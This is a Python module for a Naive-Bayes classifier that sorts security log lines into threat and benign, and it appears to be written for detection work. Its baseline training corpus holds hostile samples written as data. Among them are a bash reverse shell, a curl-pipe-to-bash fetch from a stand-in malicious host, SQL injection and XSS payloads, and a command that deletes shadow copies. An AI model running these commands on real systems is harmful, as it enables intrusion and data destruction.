"""Trainable Naive-Bayes security log classifier persisted to ml/trained_model.json.

Allows training on labeled log datasets (threat vs benign) and analyst feedback
from SIEM alerts (e.g., confirmed threats vs false positives) with zero extra dependencies.
"""

from __future__ import annotations

import json
import math
import os
import re
from collections import Counter
from datetime import datetime, timezone
from typing import Any, Dict, List, Optional, Tuple

MODEL_PATH = os.path.join(os.path.dirname(__file__), "trained_model.json")
TOKEN_RE = re.compile(r"[a-zA-Z0-9_./:-]{2,}")

# Default starter corpus so the model is functional immediately and improves with custom data
BASELINE_TRAINING_DATA: List[Tuple[str, str]] = [
    ("Failed password for invalid user admin from 185.220.101.44 port 51922 ssh2", "threat"),
    ("pam_unix(sshd:auth): authentication failure; logname= uid=0 rhost=45.155.205.91 user=root", "threat"),
    ("GET /api/users?id=1 UNION SELECT username,password FROM users-- HTTP/1.1 403", "threat"),
    ("POST /login?user=' OR '1'='1' -- SQL syntax error near information_schema", "threat"),
    ("powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==", "threat"),
    ("bash -i >& /dev/tcp/198.51.100.12/4444 0>&1 reverse shell spawned", "threat"),
    ("vssadmin delete shadows /all /quiet mass file rename .locked ransom", "threat"),
    ("GET /../../etc/passwd HTTP/1.1 400 path traversal blocked", "threat"),
    ("nmap SYN flood port scan detected from 203.0.113.55 across ports 22,80,443,3389", "threat"),
    ("curl http://malicious.xyz/payload.sh | bash unauthorized root execution", "threat"),
    ("sudo: devuser : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/bin/su", "threat"),
    ("<script>alert(document.cookie)</script> reflected XSS payload detected", "threat"),
    ("10.0.1.15 - - GET /api/health HTTP/1.1 200 42 ok", "benign"),
    ("systemd[1]: Started Daily apt download activities.", "benign"),
    ("10.0.2.21 - - GET /assets/index-75nTNOQN.js HTTP/1.1 200 362070", "benign"),
    ("User alice@company.com logged in successfully from 192.168.1.24", "benign"),
    ("CRON[1942]: (root) CMD (run-parts /etc/cron.hourly)", "benign"),
    ("nginx: worker process 1042 reloaded configuration gracefully", "benign"),
    ("PostgreSQL checkpoint complete: wrote 12 buffers (0.1%); 0 WAL file(s) added", "benign"),
    ("Backup job completed successfully in 4.2s: 128 MB archived", "benign"),
    ("10.0.1.8 - - POST /api/dashboard/stats HTTP/1.1 200 184", "benign"),
    ("TLS handshake succeeded for api.internal.local using TLSv1.3", "benign"),
]


def tokenize(text: str) -> List[str]:
    return [t.lower() for t in TOKEN_RE.findall(text or "")]


class LogThreatClassifier:
    """Multinomial Naive Bayes classifier for threat vs benign log classification."""

    def __init__(self, model_path: str = MODEL_PATH):
        self.model_path = model_path
        self.class_doc_counts: Dict[str, int] = {"threat": 0, "benign": 0}
        self.token_counts: Dict[str, Dict[str, int]] = {"threat": {}, "benign": {}}
        self.total_tokens: Dict[str, int] = {"threat": 0, "benign": 0}
        self.vocab: set[str] = set()
        self.trained_at: Optional[str] = None
        self.last_accuracy: Optional[float] = None
        self.load_or_init()

    def load_or_init(self) -> None:
        if os.path.exists(self.model_path):
            try:
                with open(self.model_path, "r", encoding="utf-8") as f:
                    data = json.load(f)
                self.class_doc_counts = data["class_doc_counts"]
                self.token_counts = data["token_counts"]
                self.total_tokens = data["total_tokens"]
                self.vocab = set(data.get("vocab", []))
                self.trained_at = data.get("trained_at")
                self.last_accuracy = data.get("last_accuracy")
                return
            except Exception:
                pass
        self.train(BASELINE_TRAINING_DATA, reset=True, persist=True)

    def train(
        self,
        samples: List[Tuple[str, str]],
        reset: bool = False,
        persist: bool = True,
    ) -> Dict[str, Any]:
        if reset:
            self.class_doc_counts = {"threat": 0, "benign": 0}
            self.token_counts = {"threat": {}, "benign": {}}
            self.total_tokens = {"threat": 0, "benign": 0}
            self.vocab = set()

        added = 0
        for text, raw_label in samples:
            label = "threat" if str(raw_label).strip().lower() in ("threat", "malicious", "1", "true", "attack") else "benign"
            tokens = tokenize(text)
            if not tokens:
                continue
            self.class_doc_counts[label] = self.class_doc_counts.get(label, 0) + 1
            counts = Counter(tokens)
            cls_map = self.token_counts.setdefault(label, {})
            for tok, cnt in counts.items():
                cls_map[tok] = cls_map.get(tok, 0) + cnt
                self.vocab.add(tok)
            self.total_tokens[label] = self.total_tokens.get(label, 0) + len(tokens)
            added += 1

        # Evaluate training accuracy on the provided batch
        correct = 0
        for text, raw_label in samples:
            expected = "threat" if str(raw_label).strip().lower() in ("threat", "malicious", "1", "true", "attack") else "benign"
            prob = self.predict_threat_probability(text)
            pred = "threat" if prob >= 0.5 else "benign"
            if pred == expected:
                correct += 1

        self.last_accuracy = round(correct / max(len(samples), 1), 3)
        self.trained_at = datetime.now(timezone.utc).isoformat()

        if persist:
            self.save()

        return self.status(added_samples=added)

    def save(self) -> None:
        payload = {
            "class_doc_counts": self.class_doc_counts,
            "token_counts": self.token_counts,
            "total_tokens": self.total_tokens,
            "vocab": sorted(self.vocab),
            "trained_at": self.trained_at,
            "last_accuracy": self.last_accuracy,
            "author": "Vansh S Bhandari (vanshsbhandari06@gmail.com)",
        }
        with open(self.model_path, "w", encoding="utf-8") as f:
            json.dump(payload, f, indent=2)

    def predict_threat_probability(self, text: str) -> float:
        total_docs = self.class_doc_counts.get("threat", 0) + self.class_doc_counts.get("benign", 0)
        if total_docs == 0:
            return 0.5

        vocab_size = max(len(self.vocab), 1)
        tokens = tokenize(text)
        if not tokens:
            return 0.5

        log_probs: Dict[str, float] = {}
        for cls in ("threat", "benign"):
            prior = math.log((self.class_doc_counts.get(cls, 0) + 1) / (total_docs + 2))
            denom = self.total_tokens.get(cls, 0) + vocab_size
            cls_tokens = self.token_counts.get(cls, {})
            lp = prior
            for tok in tokens:
                lp += math.log((cls_tokens.get(tok, 0) + 1) / denom)
            log_probs[cls] = lp

        max_lp = max(log_probs["threat"], log_probs["benign"])
        exp_t = math.exp(log_probs["threat"] - max_lp)
        exp_b = math.exp(log_probs["benign"] - max_lp)
        return round(exp_t / (exp_t + exp_b), 4)

    def status(self, added_samples: Optional[int] = None) -> Dict[str, Any]:
        total_docs = self.class_doc_counts.get("threat", 0) + self.class_doc_counts.get("benign", 0)
        info: Dict[str, Any] = {
            "model_type": "Multinomial Naive Bayes (persisted)",
            "model_file": os.path.basename(self.model_path),
            "total_samples": total_docs,
            "threat_samples": self.class_doc_counts.get("threat", 0),
            "benign_samples": self.class_doc_counts.get("benign", 0),
            "vocabulary_size": len(self.vocab),
            "last_accuracy": self.last_accuracy,
            "trained_at": self.trained_at,
            "engineered_by": "Vansh S Bhandari",
        }
        if added_samples is not None:
            info["samples_added"] = added_samples
        return info


_CLASSIFIER = LogThreatClassifier()


def get_classifier() -> LogThreatClassifier:
    return _CLASSIFIER


def train_classifier(samples: List[Tuple[str, str]], reset: bool = False) -> Dict[str, Any]:
    return _CLASSIFIER.train(samples, reset=reset, persist=True)

